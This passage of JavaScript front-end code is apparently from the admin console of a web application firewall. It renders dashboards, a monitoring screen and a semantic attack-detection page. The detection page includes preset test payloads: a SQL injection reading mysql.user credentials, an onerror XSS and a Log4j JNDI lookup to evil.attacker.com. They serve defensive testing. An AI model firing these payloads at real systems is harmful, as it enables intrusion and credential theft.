  const maxUri = Math.max(1, ...topUris.map(u => Number(u.count || 0)));
  const uriBars = topUris.length
    ? append(el('div', 'rank-list'), ...topUris.map(u => {
        const row = el('div', 'rank-row');
        const bg = el('div', 'rank-bg');
        bg.style.width = `${Math.max(5, (Number(u.count || 0) / maxUri) * 100)}%`;
        append(row, bg, el('span', 'rank-path', u.key), el('span', 'rank-count', number(u.count)));
        return row;
      }))
    : empty('暂无高频受访路径', '业务流量接入后自动展示 Top 路径排行');
  const rankCard = panel('热门受访与受攻路径 Top 6', '按实时命中频次排序', uriBars, button('流量分析', () => ctx.navigate('analytics'), 'sm'));

  // Row 3: 3-Column FBI-WAF Operational Strip
  const siteStripRows = sitesList.slice(0, 5).map(s => [
    append(el('div'), el('strong', '', s.name || s.id), el('div', 'sub mono', list(s.domains)[0] || s.id)),
    badge(s.mode === 'block' ? '防护中' : s.mode === 'monitor' ? '观察' : '停用', s.mode === 'block' ? 'good' : s.mode === 'monitor' ? 'warn' : ''),
    button('8 Tab', () => ctx.navigate('site_detail', { id: s.id }), 'sm'),
  ]);
  const ipStripRows = list(rep.ip_report).slice(0, 5).map(r => [
    append(el('div'), el('strong', 'mono', r.ip), el('div', 'sub', `${r.country || '未知'}${r.is_idc ? ' · IDC' : ''}`)),
    badge(number(r.blocked), 'bad'),
    button('拉黑', async () => { await api('/api/cc/ban', { method: 'POST', body: { ip: r.ip, seconds: 7200 } }); ctx.toast(`已拉黑 ${r.ip}`); }, 'sm danger'),
  ]);
  const defenseRow = (name, sub, st, tone, dest) => {
    const r = el('button', 'clean-row'); r.type = 'button';
    r.addEventListener('click', () => ctx.navigate(dest));
    return append(r, append(el('div', 'clean-row-main'), el('div', 'clean-row-title', name), el('div', 'clean-row-sub', sub)), append(el('div', 'clean-row-right'), badge(st, tone), el('span', 'clean-chevron', '›')));
  };
  const healthCard = panel('五大内化防线状态', '单内核统一驱动 · 点击直达', append(
    el('div', 'clean-list'),
    defenseRow('智能词法语义引擎', `${semEnabled} / ${semTotal} 模块启用 · SQL/XSS AST`, '运行中', 'good', 'semantic'),
    defenseRow('核心规则引擎', `${number(crs.active || 19)} / ${number(crs.total || 19)} 规则族 · PL${crs.policy?.paranoia_level || 1}`, 'L1/L2', 'good', 'crs4'),
    defenseRow('CMS 虚拟补丁与防篡改', `${number(cms.enabled || 22)} / ${number(cms.total || 26)} 专项补丁生效`, '生效中', 'good', 'cms_patches'),
    defenseRow('行为基线与 RASP 联动', '行为基线学习 + TraceID 联动封禁', '就绪', 'info', 'baseline'),
    defenseRow('全防御自迭代免疫内核', '攻击与绕过实时学习 · 7 域零误报热更', '自进化中', 'good', 'autoevolve'),
    defenseRow('6 层无签名 0day 纵深防线', '解析差异 · Gadget链 · 正向边界 · 出站熔断', '防护中', 'good', 'zeroday'),
    defenseRow('威胁情报与 DLP 脱敏', `${number(fh.merged_ips)} 恶意 IP · 7 类 PII 校验`, '同步中', 'good', 'dlp_cloak')
  ));

  const alertRows = alerts.slice(0, 6).map(a => [
    el('span', 'mono small', a.trace_id),
    a.site_id || '—',
    el('span', 'mono', a.client_ip || '—'),
    verdictBadge(a.verdict),
    riskBadge(a.risk_level),
    el('span', 'small', date(a.updated_at || a.created_at)),
  ]);

  target.replaceChildren(append(
    el('div', 'stack'),
    append(el('div', 'sl-hero-grid'), heroQPS, donutCard),
    append(el('div', 'sl-mid-grid'), trendCard, rankCard),
    append(el('div', 'sl-tri-grid'),
      panel('防护应用', `共 ${sitesList.length} 个站点`, table(['站点', '状态', '进入'], siteStripRows, '暂无站点'), button('全部', () => ctx.navigate('sites'), 'sm')),
      panel('攻击源 IP Top 5', '高频攻击来源', table(['来源 IP', '阻断', '操作'], ipStripRows, '暂无攻击来源'), button('报表', () => ctx.navigate('statistics'), 'sm')),
      healthCard
    ),
    panel('实时安全拦截动态', '最新融合检测与阻断流水', table(['TRACE ID', '目标应用', '来源 IP', '裁决', '风险', '时间'], alertRows, '当前暂无实时拦截记录'), button('攻击事件与日志', () => ctx.navigate('events'), 'sm'))
  ));

  // 5-second live QPS refresh
  const timer = setInterval(async () => {
    if (!ctx.active() || !qpsNumEl.isConnected) { clearInterval(timer); return; }
    try {
      const a2 = await ctx.get('/api/v1/analytics/overview');
      if (!ctx.active() || !qpsNumEl.isConnected) return;
      qpsNumEl.textContent = number(a2.qps_5s || 0, 1);
      qpsHistory.push(Number(a2.qps_5s || 0));
      if (qpsHistory.length > 20) qpsHistory.shift();
      sparkBox.replaceChildren(renderSparklineSVG(qpsHistory));
    } catch { /* ignore transient poll */ }
  }, 5000);
}

/* ==================== 15) FBI-WAF Fullscreen Dark Command Center (#/screen) ==================== */
async function slBigscreen(target, ctx) {
  const [ovRes, anRes, tsRes, repRes, fhRes, sitesRes, alertRes] = await Promise.allSettled([
    ctx.get('/api/v1/stats/overview'),
    ctx.get('/api/v1/analytics/overview'),
    ctx.get('/api/v1/stats/timeseries'),
    ctx.get('/api/v1/analytics/reports'),
    ctx.get('/api/v1/feedhub'),
    ctx.get('/api/v1/sites'),
    ctx.get('/api/v1/alerts?limit=10'),
  ]);
  if (!ctx.active()) return;
  const ov = ovRes.status === 'fulfilled' ? (ovRes.value || {}) : {};
  const an = anRes.status === 'fulfilled' ? (anRes.value || {}) : {};
  const ts = tsRes.status === 'fulfilled' ? list(tsRes.value?.points || tsRes.value?.series || tsRes.value) : [];
  const rep = repRes.status === 'fulfilled' ? (repRes.value || {}) : {};
  const fh = fhRes.status === 'fulfilled' ? (fhRes.value || {}) : {};
  const sitesList = sitesRes.status === 'fulfilled' ? list(sitesRes.value?.sites || sitesRes.value) : [];
  const alerts = alertRes.status === 'fulfilled' ? list(alertRes.value?.alerts) : [];

  const clockEl = el('span', 'mono small', new Date().toLocaleString('zh-CN', { hour12: false }));

  // Cyber SVG Shield & Node Threat Map
  const mapSvg = svgEl('svg', { viewBox: '0 0 640 240', class: 'sl-bs-map-svg', role: 'img', 'aria-label': '实时安全防护节点拓扑态势图' });
  for (let gx = 40; gx < 640; gx += 60) mapSvg.append(svgEl('line', { x1: gx, y1: 0, x2: gx, y2: 240, stroke: 'rgba(11,193,140,0.08)', 'stroke-width': 1 }));
  for (let gy = 30; gy < 240; gy += 45) mapSvg.append(svgEl('line', { x1: 0, y1: gy, x2: 640, y2: gy, stroke: 'rgba(11,193,140,0.08)', 'stroke-width': 1 }));
  const nodes = [[110, 70, '边缘清洗'], [140, 175, '核心规则'], [520, 68, '词法语义'], [505, 172, 'RASP/HIPS'], [320, 36, '全球情报']];
  nodes.forEach(([nx, ny, lbl]) => {
    mapSvg.append(svgEl('line', { x1: nx, y1: ny, x2: 320, y2: 124, stroke: 'rgba(11,193,140,0.45)', 'stroke-width': 1.5, 'stroke-dasharray': '4 4' }));
    mapSvg.append(svgEl('circle', { cx: nx, cy: ny, r: 7, fill: '#0bc18c' }));
    const t = svgEl('text', { x: nx, y: ny + 22, 'text-anchor': 'middle', class: 'sl-bs-node-lbl' });
    t.textContent = lbl;
    mapSvg.append(t);
  });
  mapSvg.append(svgEl('circle', { cx: 320, cy: 124, r: 44, fill: 'rgba(11,193,140,0.1)', stroke: 'rgba(11,193,140,0.5)', 'stroke-width': 1.5 }));
  mapSvg.append(svgEl('circle', { cx: 320, cy: 124, r: 26, fill: '#0bc18c' }));
  const coreTxt = svgEl('text', { x: 320, y: 128, 'text-anchor': 'middle', class: 'sl-bs-core-lbl' });
  coreTxt.textContent = 'FBI-WAF';
  mapSvg.append(coreTxt);

  const screen = append(
    el('div', 'sl-bigscreen'),
    append(
      el('header', 'sl-bs-header'),
      append(el('div', 'row'), badge('LIVE 实时防护中', 'good', true), clockEl),
      append(el('div', 'sl-bs-title'), document.createTextNode('FBI-WAF '), el('span', '', '实时安全防护大屏')),
      button('退出全屏大屏', () => ctx.navigate('dashboard'), 'sm')
    ),
    append(
      el('div', 'sl-bs-grid'),
      // Left col
      append(el('div', 'sl-bs-col'),
        append(el('div', 'sl-bs-card'), el('h3', '', '核心运行指标'),
          append(el('div', 'sl-bs-big-nums'),
            append(el('div', 'sl-bs-num-box'), el('span', '', '实时 QPS'), el('strong', '', number(an.qps_5s || 0, 1))),
            append(el('div', 'sl-bs-num-box'), el('span', '', '累计拦截'), el('strong', 'bad', number(an.blocked_total || 0))),
            append(el('div', 'sl-bs-num-box'), el('span', '', '情报 IP 库'), el('strong', 'info', number(fh.merged_ips || 0)))
          )
        ),
        append(el('div', 'sl-bs-card'), el('h3', '', '实时流量与拦截曲线'), renderTrendChart(ts))
      ),
      // Center col
      append(el('div', 'sl-bs-col'),
        append(el('div', 'sl-bs-card'), el('h3', '', '全栈纵深防御实时态势拓扑'), mapSvg),
        append(el('div', 'sl-bs-card'), el('h3', '', '实时拦截滚动事件流'),
          alerts.length
            ? append(el('div', 'sl-bs-list'), ...alerts.slice(0, 6).map(a => append(el('div', 'sl-bs-row'), el('span', 'mono', a.client_ip || '—'), el('span', '', a.site_id || '—'), verdictBadge(a.verdict), el('span', 'mono small', date(a.created_at)))))
            : el('p', 'small', '当前无攻击拦截事件，全站处于平稳运行状态。')
        )
      ),
      // Right col
      append(el('div', 'sl-bs-col'),
        append(el('div', 'sl-bs-card'), el('h3', '', '受保护站点概览'),
          append(el('div', 'sl-bs-list'), ...sitesList.slice(0, 6).map(s => append(el('div', 'sl-bs-row'), el('strong', '', s.name || s.id), badge(s.mode === 'block' ? '阻断' : '观察', s.mode === 'block' ? 'good' : 'warn'))))
        ),
        append(el('div', 'sl-bs-card'), el('h3', '', '攻击源 IP Top 6'),
          list(rep.ip_report).length
            ? append(el('div', 'sl-bs-list'), ...list(rep.ip_report).slice(0, 6).map(r => append(el('div', 'sl-bs-row'), el('span', 'mono', r.ip), el('span', 'small', r.country || '未知'), badge(number(r.blocked), 'bad'))))
            : el('p', 'small', '暂无攻击源 IP 记录')
        ),
        append(el('div', 'sl-bs-card'), el('h3', '', '版本与安全评分'),
          append(el('div', 'sl-bs-row'), el('span', '', '引擎版本'), el('strong', 'mono', `v${ov.version || '2.3.0'}`)),
          append(el('div', 'sl-bs-row'), el('span', '', '安全态势分'), badge(`${rep.posture?.score ?? 100} 分 (${rep.posture?.grade || '优秀'})`, 'good'))
        )
      )
    )
  );
  target.replaceChildren(screen);

  const tick = setInterval(() => {
    if (!ctx.active() || !clockEl.isConnected) { clearInterval(tick); return; }
    clockEl.textContent = new Date().toLocaleString('zh-CN', { hour12: false });
  }, 1000);
}

/* ==================== 16) FBI-WAF Smart Semantic Analysis + Daily Today-Only AI Learning ==================== */
async function slSemantic(target, ctx) {
  const [data, packsRes, smart] = await Promise.all([
    ctx.get('/api/v1/semantic-modules'),
    ctx.get('/api/v1/semantic-packs').catch(() => ({ items: [] })),
    ctx.get('/api/v1/semantic/smart').catch(() => null),
  ]);
  if (!ctx.active()) return;
  const packs = list(packsRes.items);
  let mods = list(data.modules).map(m => ({ ...m }));
  let currentTpl = data.template || 'default';

  const smartCfg = (smart && smart.config) || { enabled: true, daily_hour: 23, daily_minute: 55, strict_today_only: true, require_zero_benign_fp: true, ai_advisory_enabled: true };
  const eng = (smart && smart.engine) || {};
  const metrics = eng.metrics || {};
  const corpusSum = eng.corpus_summary || {};
  const syncInfo = (smart && smart.corpus_sync) || {};
  const syncCfg = syncInfo.config || { auto_sync_enabled: true, sync_hour: 23, sync_minute: 40, ai_augment_enabled: true, max_new_per_day: 600, feeds: [] };
  const syncRuns = list(syncInfo.sync_runs);
  let feedItems = list(syncCfg.feeds).map(f => ({ ...f }));
  const dailyRuns = list(smart && smart.daily_runs);
  const generations = list(smart && smart.generations);
  const recentToday = list(smart && smart.recent_today);
  const todayDate = (smart && smart.today_date) || new Date().toISOString().slice(0, 10);
  const pad2 = n => String(Number(n) || 0).padStart(2, '0');

  let activeTab = 'smart';
  const root = el('div', 'stack');
  const pane = el('div', 'stack');

  const kpis = append(el('div', 'kpi-strip kpi-4'),
    ...[
      ['智能语义模型代际', `Gen #${eng.generation || 1}`, `${eng.corpus_version || 'global-semantic-v2.3.0'} · ${number(eng.trained_samples || 0)} 标本`],
      ['全球语料 F1 / 误报率', `${((metrics.f1 || 0) * 100).toFixed(1)}%`, `精确 ${((metrics.precision || 0) * 100).toFixed(1)}% · 误报 ${((metrics.fpr || 0) * 100).toFixed(2)}%`],
      ['全球标本库总量', number(syncInfo.combined_total || corpusSum.total_count || 0), `内置 ${number(syncInfo.builtin_total || corpusSum.total_count || 0)} + 每日在线同步 ${number(syncInfo.synced_total || 0)}`],
      ['AI 每日同步与自迭代', smartCfg.enabled ? `${pad2(syncCfg.sync_hour)}:${pad2(syncCfg.sync_minute)} 同步 → ${pad2(smartCfg.daily_hour)}:${pad2(smartCfg.daily_minute)} 训练` : '已暂停', '每日更新全球源 + 严格仅学当日样本'],
    ].map(([l, v, m]) => append(el('div', 'kpi-cell'), el('div', 'kpi-label', l), el('div', 'kpi-num small-num', v), el('div', 'kpi-meta', m)))
  );

  const applyTemplate = async (tpl, label) => {
    if (!await confirmAction('切换防护强度预设', `确认将 15 项语义分析模块整体切换为「${label}」？`)) return;
    try {
      await api('/api/v1/semantic-modules', { method: 'PUT', body: { template: tpl } });
      ctx.toast(`已切换至「${label}」并实时生效`);
      await ctx.reload();
    } catch (e) { ctx.toast(e.message, 'error'); }
  };

  const stateOf = m => {
    if (m.mode === 'off') return 'off';
    if (m.mode === 'observe') return 'observe';
    return m.level === 'high' ? 'strict' : 'balanced';
  };
  const saveModules = async () => {
    const payload = {};
    mods.forEach(m => { payload[m.id] = { mode: m.mode, level: m.level }; });
    await api('/api/v1/semantic-modules', { method: 'PUT', body: { template: currentTpl, modules: payload } });
  };

  function draw() {
    root.replaceChildren(
      kpis,
      tabBar([
        ['smart', '智能语义与每日学习总控'],
        ['feeds', '全球标本库每日同步源', feedItems.length],
        ['modules', '策略预设与 15 模块', mods.length],
        ['history', '每日迭代与代际回滚', dailyRuns.length],
        ['samples', '今日样本桶明细', recentToday.length],
      ], activeTab, k => { activeTab = k; draw(); }),
      pane
    );

    if (activeTab === 'smart') {
      // 1) FBI-WAF-grade Real-time Smart Semantic Inspector
      const inspectForm = el('form', 'stack');
      const inspectInp = field('待剖析测试载荷（支持多层 URL/HTML/Unicode/Hex/Base64 递归解码）', "1' /*!50000UNION*/ SELECT user,password FROM mysql.user--", { multiline: true, rows: 3 });
      const inspectOut = el('div', 'stack');
      const runInspectBtn = button('执行智能语义实时剖析', null, 'primary sm');
      runInspectBtn.type = 'submit';

      const doInspect = async () => {
        await busy(runInspectBtn, async () => {
          try {
            const v = await api('/api/v1/semantic/smart/inspect', { method: 'POST', body: { payload: inspectInp.input.value } });
            const isBlock = !!v.malicious;
            const summaryRow = append(el('div', 'row'),
              badge(isBlock ? `BLOCK · ${v.attack_type || 'attack'}` : 'ALLOW · 安全放行', isBlock ? 'bad' : 'good'),
              badge(`置信度 ${((v.confidence || 0) * 100).toFixed(1)}%`, isBlock ? 'bad' : 'info'),
              badge(`词法 AST 得分 ${v.lexical_score || 0}`, 'info'),
              badge(`ML 概率 ${((v.ml_probability || 0) * 100).toFixed(1)}%`, 'info'),
              badge(`递归解码 ${v.decode_depth || 0} 层`, ''),
              badge(`模型 Gen #${v.model_generation || 1}`, ''),
              v.sql_fingerprint ? badge(`SQL 指纹 ${v.sql_fingerprint}`, 'warn') : null,
              v.benign_prose_guard ? badge('自然语言零误报守卫已保护', 'good') : null
            );
            const reasonText = list(v.matched_reasons).length
              ? `命中依据：${list(v.matched_reasons).join(' | ')}`
              : '未命中恶意语法树或自学习特征，自然语言/正常业务文本安全放行。';
            const featText = list(v.top_features).length
              ? `关键语义特征：${list(v.top_features).join(', ')}`
              : '';
            inspectOut.replaceChildren(
              append(el('div', `notice ${isBlock ? 'error' : 'success'} stack`),
                summaryRow,
                el('div', 'small', reasonText),
                featText ? el('code', 'small', featText) : null
              )
            );
          } catch (err) {
            ctx.toast(err.message, 'error');
          }
        });
      };
      inspectForm.addEventListener('submit', e => { e.preventDefault(); doInspect(); });

      const presetsRow = append(el('div', 'row'),
        button('MySQL 注释绕过 SQLi', () => { inspectInp.input.value = "1' /*!50000UNION*/ SELECT user,password FROM mysql.user--"; doInspect(); }, 'sm'),
        button('SVG/IMG 变形 XSS', () => { inspectInp.input.value = '<img/src=1/onerror=confirm(document.domain)>'; doInspect(); }, 'sm'),
        button('Jinja2 / Log4j 0day', () => { inspectInp.input.value = '${jndi:ldap://evil.attacker.com/a}'; doInspect(); }, 'sm'),
        button('正常自然语言（防误报）', () => { inspectInp.input.value = 'Please select your preferred union membership plan and update your profile from settings'; doInspect(); }, 'sm')
      );
      append(inspectForm, presetsRow, inspectInp.wrap, append(el('div', 'actions'), runInspectBtn), inspectOut);

      // 2) AI Daily Today-Only Self-Learning Control Panel
      const trainNowBtn = button('立即执行今日 AI 样本学习', async () => {
        await busy(trainNowBtn, async () => {
          try {
            const res = await api('/api/v1/semantic/smart/train-today', { method: 'POST', body: { trigger: 'manual' } });
            const run = (res && res.run) || {};
            ctx.toast(run.summary || '已完成今日样本智能学习');
            await ctx.reload();
          } catch (err) { ctx.toast(err.message, 'error'); }
        });
      }, 'primary sm');

      const cfgForm = el('form', 'stack');
      const tEn = toggle('启用 AI 每日自动学习与自迭代', '每天按设定时间自动学习当日新增攻击/绕过/误报样本，原子切换至下一代智能语义模型。', !!smartCfg.enabled);
      const tZeroFP = toggle('强制零误报良性回归门禁', '新代际模型必须在全球良性语料集上达到 0% 误报，否则自动拒绝上线。', smartCfg.require_zero_benign_fp !== false);
      const tAdv = toggle('启用受限只读 AI 每日学习总结', '严格受 AI 5 层硬护栏约束（仅读脱敏统计，无写配置/执行权限）。', !!smartCfg.ai_advisory_enabled);
      const hourInp = field('每日自动学习小时（0–23）', smartCfg.daily_hour ?? 23, { type: 'number', min: 0, max: 23 });
      const minInp = field('每日自动学习分钟（0–59）', smartCfg.daily_minute ?? 55, { type: 'number', min: 0, max: 59 });
      const maxInp = field('单日样本桶上限', smartCfg.max_samples_per_day || 5000, { type: 'number', min: 100, max: 50000 });
      const saveCfgBtn = button('保存每日调度配置', null, 'primary sm'); saveCfgBtn.type = 'submit';
      append(cfgForm,
        append(el('div', 'notice success stack'),
          append(el('div', 'row'), badge('严格仅学习当日样本 · 硬锁定', 'good'), badge(`当前日期桶 ${todayDate}`, 'info')),
          el('div', 'small', '每日自动迭代严格按本地 YYYY-MM-DD 切分样本桶，只学习当日新样本并显式跳过非当日历史数据，避免陈旧脏样本污染模型。')
        ),
        tEn.wrap, tZeroFP.wrap, tAdv.wrap,
        append(el('div', 'form-grid'), hourInp.wrap, minInp.wrap, maxInp.wrap),
        append(el('div', 'actions'), saveCfgBtn)
      );
      cfgForm.addEventListener('submit', async e => {
        e.preventDefault();
        await busy(saveCfgBtn, async () => {
          try {
            await api('/api/v1/semantic/smart/config', {
              method: 'PUT',
              body: {
                enabled: tEn.input.checked,
                daily_hour: Number(hourInp.input.value),
                daily_minute: Number(minInp.input.value),
                strict_today_only: true,
                require_zero_benign_fp: tZeroFP.input.checked,
                max_samples_per_day: Number(maxInp.input.value) || 5000,
                retention_days: smartCfg.retention_days || 7,
                ai_advisory_enabled: tAdv.input.checked,
              },
            });
            ctx.toast('AI 每日仅学当日样本策略已保存');
            await ctx.reload();
          } catch (err) { formFeedback(cfgForm, err); }
        });
      });

      const sampleForm = el('form', 'stack');
      const sLabel = field('样本标注类型', '1', { choices: [['1', '攻击 / 新型绕过样本（label=1 · 强化拦截）'], ['0', '正常业务 / 误报纠偏样本（label=0 · 降低误报）']] });
      const sType = field('威胁分类', 'sqli', { choices: [['sqli', 'SQL 注入'], ['xss', 'XSS 跨站'], ['rce', '命令/代码执行'], ['ssti', 'SSTI / JNDI / 表达式'], ['lfi', '文件包含 / 路径穿越'], ['ssrf', 'SSRF'], ['deser', '反序列化'], ['nosql', 'NoSQL 注入'], ['webshell', 'Webshell'], ['benign', '正常业务文本']] });
      const sPayload = field('今日待学习样本载荷', '', { multiline: true, rows: 3, placeholder: '输入今日捕获的新型变形攻击或需纠偏的正常业务报文，收录后点击「立即执行今日 AI 样本学习」即可当场自迭代生效' });
      const addSampleBtn = button('收录至今日样本桶', null, 'sm'); addSampleBtn.type = 'submit';
      append(sampleForm, append(el('div', 'form-grid'), sLabel.wrap, sType.wrap), sPayload.wrap, append(el('div', 'actions'), addSampleBtn));
      sampleForm.addEventListener('submit', async e => {
        e.preventDefault();
        await busy(addSampleBtn, async () => {
          try {
            const res = await api('/api/v1/semantic/smart/sample', {
              method: 'POST',
              body: { payload: sPayload.input.value, label: Number(sLabel.input.value), attack_type: sType.input.value, source: 'operator' },
            });
            ctx.toast((res && res.added) ? `已收录至今日 (${todayDate}) 样本桶` : '今日样本桶中已存在相同样本');
            sPayload.input.value = '';
            await ctx.reload();
          } catch (err) { formFeedback(sampleForm, err); }
        });
      });

      // 3) Global Corpus Sources Overview
      const bySrc = corpusSum.by_source || {};
      const srcMeta = [
        ['safeline_libinjection', '词法折叠与引号逃逸语料', '多上下文引号逃逸与词法折叠指纹语料'],
        ['owasp_crs4', 'OWASP 核心攻击语料', 'SQLi / XSS / LFI / RCE / XXE / CRLF 权威标本'],
        ['portswigger', 'PortSwigger Research', 'SVG/DOM 事件变异、高阶盲注与模板注入'],
        ['payloadsat', 'PayloadsAllTheThings', 'NoSQL、SSRF、反序列化与表达式绕过标本'],
        ['seclists_blazehttp', 'SecLists / BlazeHTTP', '真实攻防对抗、协议走私与编码混淆载荷'],
        ['global_benign', '全球硬负例良性语料库', '含 SQL/HTML 关键词的自然语言与正常 API 报文（守住 0% 误报）'],
      ];
      const srcGrid = append(el('div', 'sl-matrix'), ...srcMeta.map(([k, title, desc]) =>
        append(el('div', 'sl-mod-card on'),
          append(el('div', 'sl-mod-head'), el('strong', '', title), badge(`${number(bySrc[k] || 0)} 条`, k === 'global_benign' ? 'good' : 'info')),
          el('p', 'small', desc)
        )
      ));

      const syncNowTopBtn = button('立即同步全球标本库并 AI 训练', async () => {
        await busy(syncNowTopBtn, async () => {
          try {
            const res = await api('/api/v1/semantic/smart/sync-now', { method: 'POST', body: { auto_train: true } });
            const sr = (res && res.sync_run) || {};
            ctx.toast(sr.summary || '已完成全球标本库同步与 AI 训练');
            await ctx.reload();
          } catch (err) { ctx.toast(err.message, 'error'); }
        });
      }, 'primary sm');

      pane.replaceChildren(
        panel('智能语义实时剖析器', '递归多态解码 + SQLChop/XSSChop 词法 AST + 全球语料混合 ML 模型实时联合裁决', append(el('div', 'panel-body'), inspectForm)),
        panel('AI 每日自动学习与自迭代中心', `今日 (${todayDate}) 样本 ${number(smart ? smart.today_samples : 0)} 条（待学 ${number(smart ? smart.today_unlearned : 0)} 条）· 已隔离非当日 ${number(smart ? smart.other_days_samples : 0)} 条`,
          append(el('div', 'panel-body stack'),
            append(el('div', 'grid'), cfgForm, sampleForm)
          ),
          trainNowBtn
        ),
        panel(`全球权威语义训练标本库（${feedItems.length} 大全球源）`, `版本 ${eng.corpus_version || 'global-semantic-v2.3.0'} · 总计 ${number(corpusSum.total_count || syncInfo.combined_total || 0)} 条（攻击 ${number(corpusSum.attack_count || 0)} / 良性 ${number(corpusSum.benign_count || 0)} · 覆盖 OWASP 核心规则集 / PayloadsAllTheThings / OWASP FuzzDB / Bo0oM / BLNS）`,
          append(el('div', 'panel-body stack'),
            srcGrid,
            append(el('div', 'actions'), button(`管理全部 ${feedItems.length} 个每日自动同步源与可信镜像`, () => { activeTab = 'feeds'; draw(); }, 'sm'))
          ),
          syncNowTopBtn
        )
      );
      doInspect();
    } else if (activeTab === 'feeds') {
      const syncBtn = button('立即在线同步全球标本并 AI 训练', async () => {
        await busy(syncBtn, async () => {
          try {
            const res = await api('/api/v1/semantic/smart/sync-now', { method: 'POST', body: { auto_train: true } });
            const sr = (res && res.sync_run) || {};
            ctx.toast(sr.summary || '全球标本库同步完成');
            await ctx.reload();
          } catch (err) { ctx.toast(err.message, 'error'); }
        });
      }, 'primary sm');

      const fForm = el('form', 'stack');
      const tAutoSync = toggle('启用每日自动在线同步全球权威标本库', '每天定时拉取 6 大权威开源仓库与自定义源的新增攻击/防御样本，去重入桶后自动联动 AI 今日学习。', !!syncCfg.auto_sync_enabled);
      const tAug = toggle('启用 AI 对抗变体合成增强训练', '自动对当日新增攻击与绕过样本生成 URL 编码、大小写与参数封装变体，让模型泛化识别整类变种。', syncCfg.ai_augment_enabled !== false);
      const tCross = toggle('启用跨镜像双源 SHA-256 字节级交叉校验（防镜像投毒 · 强烈推荐）', '同步时自动比对 2 个独立官方 CDN 边缘节点（如 Fastly vs Gcore）的 SHA-256 摘要，字节不一致直接拦截告警；同时启用 HTML 劫持拦截、良性词投毒清洗与 794 条零误报回归门禁。', syncCfg.cross_verify_mirrors !== false);
      const mirrorSel = field('国内加速 · 可信官方镜像站策略（绝不使用野生个人代理）', syncCfg.mirror_profile || 'auto_cn_safe', {
        full: true,
        choices: [
          ['auto_cn_safe', '国内推荐 · 官方多 CDN 智能容灾（jsDelivr Fastly → Gcore → Global → GitHub）'],
          ['jsdelivr_fastly', 'jsDelivr Fastly 官方 CDN（fastly.jsdelivr.net）'],
          ['jsdelivr_gcore', 'jsDelivr Gcore 官方 CDN（gcore.jsdelivr.net）'],
          ['jsdelivr_cdn', 'jsDelivr Global 官方 CDN（cdn.jsdelivr.net）'],
          ['direct_github', 'GitHub 官方源站直连（raw.githubusercontent.com · 海外/专线）'],
          ['custom_mirror', '企业自建私有 HTTPS 镜像站（内网自主可控）'],
        ],
        hint: '仅信任全球审计的 jsDelivr 官方多线 CDN 或企业自建 HTTPS 镜像；严禁任何未知个人反代域名。',
      });
      const customMirrorInp = field('企业私有镜像站前缀（仅在选择「企业自建私有 HTTPS 镜像站」时使用）', syncCfg.custom_mirror_base || '', {
        full: true,
        mono: true,
        placeholder: '例如：https://mirror.corp.internal/github-raw',
        hint: '自动映射为 {前缀}/{owner}/{repo}/{branch}/{path}，强制 HTTPS 与防 SSRF 校验。',
      });
      const shInp = field('每日同步小时（0–23）', syncCfg.sync_hour ?? 23, { type: 'number', min: 0, max: 23 });
      const smInp = field('每日同步分钟（0–59）', syncCfg.sync_minute ?? 40, { type: 'number', min: 0, max: 59 });
      const capInp = field('单日最大新增标本上限', syncCfg.max_new_per_day || 2500, { type: 'number', min: 50, max: 10000 });

      const antiPoisonBanner = append(el('div', 'notice success stack'),
        append(el('div', 'row'), badge('4 层防投毒安全门禁在线', 'good'), badge('仅信任官方 CDN / 私有 HTTPS 镜像', 'info'), badge('794 条良性语料 0 误报强验', 'good')),
        el('div', 'small', '① 仅允许 jsDelivr 官方多线 CDN / GitHub 官方源 / 企业私有 HTTPS，拦截非白名单重定向；② 跨镜像双源 SHA-256 字节一致性校验，单节点被篡改直接拒收；③ 自动清洗 HTML 劫持页与正常业务词投毒行；④ 训练后必过全量 794 条良性语料零误报回归门禁。')
      );

      const feedListWrap = el('div', 'stack scroll-box');
      let feedFilter = '';
      const feedSearch = el('input', 'input');
      feedSearch.type = 'search';
      feedSearch.placeholder = '搜索同步源名称、类别或 URL（可在下方框内上下滑动查看全部 32 个源）…';
      const renderFeedCards = () => {
        feedListWrap.replaceChildren();
        const q = feedFilter.trim().toLowerCase();
        const visible = feedItems.map((f, idx) => ({ f, idx })).filter(({ f }) => !q || `${f.name || ''} ${f.source_key || ''} ${f.attack_type || ''} ${f.url || ''}`.toLowerCase().includes(q));
        if (!visible.length) {
          feedListWrap.append(empty('未匹配到同步源', '请尝试其他关键词或清空搜索框。'));
          return;
        }
        visible.forEach(({ f, idx }) => {
          const card = el('div', `sl-mod-card${f.enabled ? ' on' : ''} stack`);
          const sw = el('input'); sw.type = 'checkbox'; sw.checked = !!f.enabled; sw.setAttribute('role', 'switch'); sw.setAttribute('aria-label', f.name || f.id);
          sw.addEventListener('change', () => { f.enabled = sw.checked; renderFeedCards(); });
          const urlIn = field('权威源规范 URL（自动经所选官方可信镜像加速拉取）', f.url || '', { mono: true, full: true });
          urlIn.input.addEventListener('input', () => { f.url = urlIn.input.value.trim(); });
          const stBadge = f.last_status === 'ok'
            ? badge(`同步正常 · 拉取 ${number(f.last_fetched || 0)} 条`, 'good')
            : (f.last_status === 'poison_blocked'
              ? badge(`防投毒已拦截：${f.last_error || '校验异常'}`, 'bad')
              : (f.last_status === 'unreachable'
                ? badge(`离线/未连通：${f.last_error || '检查网络'}`, 'warn')
                : badge(f.enabled ? '等待每日同步' : '已停用', '')));
          const verifyRow = (f.last_mirror_used || f.last_sha256)
            ? append(el('div', 'row'),
                f.cross_verified ? badge('双源 SHA-256 交叉验真 ✓', 'good') : null,
                f.last_mirror_used ? badge(`镜像：${f.last_mirror_used}`, 'info') : null,
                f.last_sha256 ? el('code', 'small', `sha256:${String(f.last_sha256).slice(0, 12)}`) : null,
                f.rejected_poison_lines > 0 ? badge(`清洗疑似噪声/投毒 ${f.rejected_poison_lines} 行`, 'warn') : null
              )
            : null;
          append(card,
            append(el('div', 'sl-mod-head'),
              append(el('div', 'row'), el('strong', '', f.name || f.id), badge(f.source_key || 'custom', 'info'), stBadge, badge(`累计入库 ${number(f.total_synced || 0)}`, '')),
              append(el('div', 'row'), sw, f.source_key === 'custom' ? button('删除', () => { feedItems.splice(idx, 1); renderFeedCards(); }, 'sm danger') : null)
            ),
            verifyRow,
            urlIn.wrap
          );
          feedListWrap.append(card);
        });
      };
      feedSearch.addEventListener('input', () => { feedFilter = feedSearch.value; renderFeedCards(); });
      renderFeedCards();

      const customName = field('自定义源名称', '', { placeholder: '例如：企业内网威胁标本库 / 自定义镜像源' });
